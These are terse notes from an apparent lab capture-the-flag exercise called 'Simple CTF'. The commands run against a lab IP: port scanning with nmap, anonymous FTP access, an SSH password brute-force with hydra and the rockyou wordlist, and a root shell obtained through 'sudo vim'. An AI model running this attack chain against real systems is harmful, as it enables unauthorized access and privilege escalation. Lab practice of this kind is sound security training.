# Simple CTF

nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.21.198 

nmap -p21,80 -sCV 10.10.21.198 

![image.png](Simple%20CTF/image.png)

ftp 10.10.21.198 

anonymous

ls

cd pub

get ForMitch.txt

hydra -l mitch -P /usr/share/wordlists/rockyou.txt ssh://10.10.21.198 -s 2222
 ssh [mitch@10.10.21.198](mailto:mitch@10.10.21.198) -p 2222
secret

**sudo vim -c '!sh'**